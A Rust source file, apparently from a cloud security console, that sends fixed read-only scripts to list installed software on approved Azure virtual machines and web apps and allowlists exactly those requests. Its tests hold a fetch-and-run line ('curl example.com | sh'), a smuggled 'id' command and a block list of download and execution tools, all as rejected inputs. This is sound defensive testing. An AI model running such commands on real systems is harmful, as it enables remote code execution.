// Copyright (c) 2026 FDAI contributors
// SPDX-License-Identifier: BUSL-1.1

//! The software list of a virtual machine or a web app, read once after a person approved it for this one.
//!
//! The Console may not run anything inside a machine. An Owner approves each machine here, and the request
//! goes to Azure with the sign-in of that person. The script is written in this program, so that nobody can
//! run another one through this page. It only reads names and versions, and what it prints is unpacked in
//! the isolated process of the code analyzer.

use super::*;

pub(super) const NAME: &str = "fdai-software-list";
pub(super) const VM_API: &str = "2024-07-01";
const WEB_API: &str = "2023-12-01";
/// Azure returns only the last 4 KB that a script in a machine prints, so the list comes in parts.
const MAX_PAGES: usize = 400;
/// How long the result of an approved check is taken.
const APPROVED_FOR_MS: u64 = 6 * 3_600_000;
pub(super) const MAX_LISTING_BYTES: usize = 8 * 1024 * 1024;

const SQL: &str = "SELECT id, lower(p->>'providerType'), p->>'subscriptionId', p->>'resourceGroup', p->>'name', p->>'location', \
        COALESCE(p #>> '{properties,storageProfile,osDisk,osType}', ''), COALESCE(p->>'kind', ''), COALESCE(p->>'state', ''), \
        COALESCE(p #>> '{properties,extended,instanceView,osName}', '') \
     FROM (SELECT id, properties->'properties' AS p, properties->>'type' AS type FROM ontology_resource WHERE object_type = 'Resource') r \
     WHERE id ~* '/providers/microsoft\\.(compute/virtualmachines|web/sites)/[^/]+$' ORDER BY 5, 1 LIMIT 5000";

macro_rules! script {
    ($name:literal) => {
        include_str!(concat!("../../../templates/setup/software/", $name))
    };
}

/// The lines of the scripts without their comments.
fn lines(parts: &[&str]) -> Vec<String> {
    parts.iter().flat_map(|part| part.lines()).filter(|l| !l.trim().is_empty() && !l.trim_start().starts_with('#')).map(str::to_owned).collect()
}

/// The request for one part of the list of a machine. The first one also makes the list.
fn vm_body(windows: bool, page: usize) -> Value {
    let number = if windows { format!("$page = {page}") } else { format!("PAGE={page}") };
    let mut script = vec![number];
    script.extend(match (windows, page) {
        (true, 1) => lines(&[script!("list.ps1"), script!("list-machine.ps1"), script!("page.ps1")]),
        (true, _) => lines(&[script!("page.ps1")]),
        (false, 1) => lines(&[script!("list.sh"), script!("list-machine.sh"), script!("page.sh")]),
        (false, _) => lines(&[script!("page.sh")]),
    });
    json!({ "commandId": if windows { "RunPowerShellScript" } else { "RunShellScript" }, "script": script })
}

/// A web app runs one command line, so the script becomes one.
fn app_body(windows: bool) -> Value {
    if !windows {
        let mut script = vec![String::from("ROOT=/home/site/wwwroot")];
        script.extend(lines(&[script!("list.sh")]));
        script.push(String::from("KEEP=/tmp/fdai-software-list; list | gzip -9n | base64 -w 0"));
        return json!({ "command": format!("bash -c \"{}\"", quoted(&script.join("\n"))), "dir": "/home" });
    }
    let mut one = String::new();
    for line in lines(&[script!("list.ps1"), script!("list-app.ps1")]) {
        let line = line.trim();
        let goes_on = ["else ", "elseif ", "catch "].iter().any(|word| line.starts_with(word)) || one.ends_with('{');
        one.push_str(if one.is_empty() { "" } else if goes_on { " " } else { "; " });
        one.push_str(line);
    }
    json!({ "command": format!("powershell -NoProfile -NonInteractive -Command \"{one}\""), "dir": "C:\\home" })
}

/// The text between two double quotes of a command line, as Windows and Kudu split it.
fn quoted(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + 256);
    let mut slashes = 0;
    for c in text.chars() {
        if c == '"' {
            // The backslashes before a quote count twice, and the quote gets its own.
            out.push_str(&"\\".repeat(slashes + 1));
        }
        slashes = if c == '\\' { slashes + 1 } else { 0 };
        out.push(c);
    }
    out.push_str(&"\\".repeat(slashes));
    out
}

pub(super) fn bodies() -> Value {
    json!({
        "vm": { "linux": [vm_body(false, 1), vm_body(false, 2)], "windows": [vm_body(true, 1), vm_body(true, 2)] },
        "app": { "linux": app_body(false), "windows": app_body(true) }
    })
}

/// Every machine and web app that FDAI knows, with what was read from it before.
pub(super) async fn targets(state: &AppState) -> Result<Vec<Value>, String> {
    let rows = state.db.query_readonly(SQL).await?.rows;
    let (read, names) = tokio::join!(
        crate::repos::code_security_enterprise::software_states(&state.db),
        crate::repos::overview::fetch_subscription_names(&state.db)
    );
    let subscription_name = |id: &str| {
        let known = names["subscriptions"].as_array().into_iter().flatten().find(|s| s["id"].as_str().is_some_and(|s| s.eq_ignore_ascii_case(id)));
        known.and_then(|s| s["name"].as_str()).unwrap_or(id).to_owned()
    };
    Ok(rows.iter().filter_map(|row| target(row, &read, &subscription_name)).collect())
}

fn target(row: &[Option<String>], read: &HashMap<String, Value>, subscription_name: &dyn Fn(&str) -> String) -> Option<Value> {
    let cell = |i: usize| crate::db::cell_str(row, i);
    let azure = azure_resource(&row[1..])?;
    let (id, disk, web, running) = (cell(0), cell(6).to_ascii_lowercase(), cell(7).to_ascii_lowercase(), cell(8).to_ascii_lowercase());
    let vm = azure.kind == "microsoft.compute/virtualmachines";
    let windows = if vm { disk == "windows" } else { !web.contains("linux") };
    // Its files are in an image, which is checked in the registry.
    if !vm && web.contains("container") {
        return None;
    }
    let state = &read.get(&format!("resource://{}", id.to_ascii_lowercase())).cloned().unwrap_or_default();
    let resource = fdai_contracts::digest::sha256_hex_raw(azure.id.to_ascii_lowercase().as_bytes());
    let subscription = cell(2);
    let (path, provider) = (azure.id.clone(), if vm { "Microsoft.Compute/virtualMachines" } else { "Microsoft.Web/sites" });
    let path = path.replace(&format!("/providers/{}/", azure.kind), &format!("/providers/{provider}/"));
    Some(json!({
        "path": path, "name": azure.name, "resource": id, "key": resource[..16], "kind": if vm { "vm" } else { "app" },
        "os": if windows { "windows" } else { "linux" }, "os_name": cell(9), "group": cell(3), "region": azure.region,
        "subscription": subscription_name(&subscription), "running": running.is_empty() || running.ends_with("running"),
        "read_at": state["read_at"], "failure": state["failure"], "origin": state["origin"]
    }))
}

/// The whole address of an allowed request.
pub(super) fn allowed(targets: &[Value], method: &str, path: &str, query: &str, body: &Value) -> Option<String> {
    let find = |path: &str| targets.iter().find(|t| t["path"] == path);
    let is_vm = |t: &Value| t["kind"] == "vm";
    if method == "GET" {
        if let Some(target) = find(path) {
            let vm = is_vm(target);
            let version = if vm { format!("api-version={VM_API}&$expand=instanceView") } else { format!("api-version={WEB_API}") };
            return Some(format!("{path}?{version}"));
        }
        return watched(targets, path, query);
    }
    if method != "POST" {
        return None;
    }
    if let Some(target) = path.strip_suffix("/runCommand").and_then(find).filter(|t| is_vm(t)) {
        let windows = target["os"] == "windows";
        let first = body["script"][0].as_str()?;
        let page = first.rsplit(['=', ' ']).next()?.parse::<usize>().ok().filter(|page| (1..=MAX_PAGES).contains(page))?;
        return (*body == vm_body(windows, page)).then(|| format!("{path}?api-version={VM_API}"));
    }
    let target = path.strip_suffix("/extensions/api/command").and_then(find).filter(|t| !is_vm(t))?;
    (*body == app_body(target["os"] == "windows")).then(|| format!("{path}?api-version={WEB_API}"))
}

/// The address where Azure tells how far a started request is, in a subscription and region of the plan.
fn watched(targets: &[Value], path: &str, query: &str) -> Option<String> {
    let parts: Vec<&str> = path.split('/').collect();
    let is = |i: usize, word: &str| parts[i].eq_ignore_ascii_case(word);
    let ok = parts.len() == 9
        && parts[0].is_empty()
        && is(1, "subscriptions")
        && targets.iter().any(|t| t["kind"] == "vm" && t["path"].as_str().and_then(|p| p.split('/').nth(2)).is_some_and(|s| s.eq_ignore_ascii_case(parts[2])))
        && is(3, "providers")
        && is(4, "Microsoft.Compute")
        && is(5, "locations")
        && safe_segment(parts[6])
        && is(7, "operations")
        && safe_segment(parts[8])
        && query.len() <= 4_000
        && query.bytes().all(|b| b.is_ascii_alphanumeric() || b"=&._%-~+/".contains(&b));
    ok.then(|| format!("{path}?{query}"))
}

/// What the record says about the machines with these keys, or `None` when one is not in the plan.
pub(super) fn described(targets: &[Value], keys: &[&str]) -> Option<Vec<Value>> {
    let row = |key: &&str| {
        let target = targets.iter().find(|t| t["key"] == **key)?;
        Some(json!({ "key": key, "name": target["name"], "resource": target["resource"], "machine": target["kind"], "group": target["group"], "subscription": target["subscription"] }))
    };
    keys.iter().map(row).collect()
}

/// The machines that may still send their list, each with the time of its approval.
pub(super) fn approved_after(before: &Value, phase: &str, keys: &[&str], now_ms: u64) -> Value {
    let mut open: serde_json::Map<String, Value> = before["approved"].as_object().cloned().unwrap_or_default();
    open.retain(|_, at| at.as_u64().is_some_and(|at| now_ms.saturating_sub(at) < APPROVED_FOR_MS));
    if phase == "started" {
        open.extend(keys.iter().map(|key| ((*key).to_owned(), json!(now_ms))));
    }
    Value::Object(open)
}

#[derive(Deserialize)]
pub(super) struct SoftwareResult {
    key: String,
    /// What the script printed.
    #[serde(default)]
    listing: String,
    /// Why there is no list.
    #[serde(default)]
    failure: String,
}

/// Reasons that the page can give. Each has its own sentence on the screens.
const FAILURES: [&str; 7] = ["no_permission", "vm_stopped", "vm_busy", "vm_agent", "not_supported", "timeout", "not_readable"];

/// Takes the list of a machine that was approved here.
pub(super) async fn take_result(State(state): State<AppState>, headers: HeaderMap, Json(sent): Json<SoftwareResult>) -> Response {
    if let Err(response) = person_for_change(&state, &headers, Item::Software).await {
        return response;
    }
    let now_ms = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_millis()) as u64;
    let (Ok(targets), Ok(last)) = tokio::join!(targets(&state), last_record(&state, Item::Software)) else {
        return refusal(StatusCode::SERVICE_UNAVAILABLE, "log_setup_not_read");
    };
    let approved = approved_after(&last, "", &[], now_ms);
    let Some(target) = targets.iter().find(|t| t["key"] == sent.key.as_str() && approved.get(&sent.key).is_some()) else {
        return refusal(StatusCode::FORBIDDEN, "software_not_approved");
    };
    let resource = target["resource"].as_str().unwrap_or_default();
    let origin = if target["kind"] == "vm" { "in_guest" } else { "app_files" };
    let packed = if sent.listing.is_empty() {
        if !FAILURES.contains(&sent.failure.as_str()) {
            return refusal(StatusCode::BAD_REQUEST, "software_result_invalid");
        }
        Err(sent.failure.as_str())
    } else {
        Ok(sent.listing.as_str())
    };
    match crate::repos::code_security_enterprise::keep_software_list(&state.db, &state.workspace_root, resource, origin, packed).await {
        Ok(found) => settings_json_response(StatusCode::OK, found),
        Err(reason) => {
            eprintln!("software list: not kept: {}", reason.replace(['\r', '\n'], " ").chars().take(300).collect::<String>());
            refusal(StatusCode::UNPROCESSABLE_ENTITY, "software_list_refused")
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const VM: &str = "/subscriptions/00000000-0000-0000-0000-000000000001/resourceGroups/rg/providers/Microsoft.Compute/virtualMachines/vm-1";
    const APP: &str = "/subscriptions/00000000-0000-0000-0000-000000000001/resourceGroups/rg/providers/Microsoft.Web/sites/app-1";

    fn plan() -> Vec<Value> {
        vec![
            json!({ "path": VM, "kind": "vm", "os": "linux", "key": "a", "name": "vm-1" }),
            json!({ "path": APP, "kind": "app", "os": "windows", "key": "b", "name": "app-1" }),
        ]
    }

    #[test]
    fn only_the_script_of_this_program_can_run_and_only_in_a_machine_of_the_plan() {
        let run = format!("{VM}/runCommand");
        let post = |path: &str, body: &Value| allowed(&plan(), "POST", path, "", body);
        assert!(post(&run, &vm_body(false, 1)).is_some_and(|url| url.ends_with("/vm-1/runCommand?api-version=2024-07-01")));
        assert!(post(&run, &vm_body(false, 37)).is_some());
        let mut other = vm_body(false, 1);
        other["script"][3] = json!("curl example.com | sh");
        let mut more = vm_body(false, 2);
        more["parameters"] = json!([{ "name": "x", "value": "y" }]);
        for (path, body) in [
            (run.as_str(), other),
            (&run, more),
            (&run, vm_body(true, 1)),
            (&run, vm_body(false, 401)),
            (&run, json!({ "commandId": "RunShellScript", "script": ["PAGE=1; id"] })),
            (&run.replace("vm-1", "vm-2"), vm_body(false, 1)),
            (&format!("{APP}/runCommand"), vm_body(true, 1)),
            (&format!("{VM}/extensions/api/command"), app_body(false)),
            (&format!("{APP}/extensions/api/command"), app_body(false)),
        ] {
            assert_eq!(post(path, &body), None, "{path} {}", body.to_string().chars().take(80).collect::<String>());
        }
        assert!(post(&format!("{APP}/extensions/api/command"), &app_body(true)).is_some());
        assert!(allowed(&plan(), "PUT", VM, "", &Value::Null).is_none() && allowed(&plan(), "DELETE", VM, "", &Value::Null).is_none());
    }

    #[test]
    fn the_progress_is_read_only_in_a_subscription_of_the_plan() {
        let at = |subscription: &str, name: &str| format!("/subscriptions/{subscription}/providers/Microsoft.Compute/locations/swedencentral/{name}");
        let own = "00000000-0000-0000-0000-000000000001";
        let get = |path: &str, query: &str| allowed(&plan(), "GET", path, query, &Value::Null);
        assert!(get(&at(own, "operations/6f3a"), "p=1-2&api-version=2024-07-01&t=63&c=MII%2Fb&s=a_b-c&h=x~").is_some());
        assert!(get(&at("00000000-0000-0000-0000-000000000002", "operations/6f3a"), "api-version=1").is_none());
        assert!(get(&at(own, "operations/../../x"), "api-version=1").is_none());
        assert!(get(&at(own, "publishers"), "api-version=1").is_none());
        assert!(get(&at(own, "operations/6f3a"), "api-version=1#x").is_none());
        assert!(get(VM, "").is_some_and(|url| url.ends_with("$expand=instanceView")));
    }

    #[test]
    fn the_command_of_a_web_app_fits_into_one_line_without_a_loose_quote() {
        let windows = app_body(true)["command"].as_str().unwrap().to_owned();
        assert!(windows.len() < 8_000, "a Windows command line ends after 8191 characters: {}", windows.len());
        assert!(!windows.contains('\n') && windows.matches('"').count() == 2);
        assert!(!windows.contains("; else") && !windows.contains("; catch"));
        let linux = app_body(false)["command"].as_str().unwrap().to_owned();
        assert!(linux.starts_with("bash -c \"ROOT=/home/site/wwwroot\n") && linux.ends_with("base64 -w 0\""));
        assert_eq!(quoted(r#"a "b" \"c\\d"#), r#"a \"b\" \\\"c\\d"#);
        // Nothing of the scripts changes the machine or opens a connection.
        for body in [vm_body(false, 1), vm_body(true, 1), app_body(false), app_body(true)] {
            let text = body.to_string().to_ascii_lowercase();
            for word in ["curl ", "wget ", "invoke-webrequest", "invoke-restmethod", "webclient", "invoke-expression", "start-process", "sudo ", "chmod ", "systemctl restart", "set-item"] {
                assert!(!text.contains(word), "{word}");
            }
        }
    }

    #[test]
    fn a_list_is_taken_only_from_an_approved_machine_and_not_for_long() {
        let open = approved_after(&json!({ "approved": { "old": 1_000, "new": 20_000_000 } }), "started", &["a"], 30_000_000);
        assert_eq!(open, json!({ "new": 20_000_000, "a": 30_000_000 }));
        assert_eq!(approved_after(&json!({}), "applied", &["a"], 5), json!({}));
        assert!(described(&plan(), &["a", "b"]).is_some_and(|rows| rows.len() == 2 && rows[0]["name"] == "vm-1"));
        assert!(described(&plan(), &["a", "zz"]).is_none());
    }

    #[test]
    fn a_target_names_its_system_and_a_web_app_with_an_image_is_left_to_the_registry() {
        let row = |kind: &str, disk: &str, web: &str, state: &str| -> Vec<Option<String>> {
            ["scope-1/x/providers/y/VM-1", kind, "00000000-0000-0000-0000-000000000001", "rg", "vm-1", "Korea Central", disk, web, state, "ubuntu"]
                .iter().map(|v| Some((*v).to_owned())).collect()
        };
        let read = HashMap::from([(String::from("resource://scope-1/x/providers/y/vm-1"), json!({ "read_at": "2026-12-31T00:00:00Z", "failure": "" }))]);
        let of = |row: &[Option<String>]| target(row, &read, &|_| String::from("Example"));
        let vm = of(&row("microsoft.compute/virtualmachines", "Linux", "", "PowerState/running")).unwrap();
        assert_eq!((&vm["path"], &vm["os"], &vm["running"], &vm["read_at"]), (&json!(VM), &json!("linux"), &json!(true), &json!("2026-12-31T00:00:00Z")));
        assert_eq!(of(&row("microsoft.compute/virtualmachines", "Windows", "", "PowerState/deallocated")).unwrap()["running"], json!(false));
        assert_eq!(of(&row("microsoft.web/sites", "", "functionapp", "Running")).unwrap()["os"], json!("windows"));
        assert!(of(&row("microsoft.web/sites", "", "app,linux,container", "Running")).is_none());
    }
}
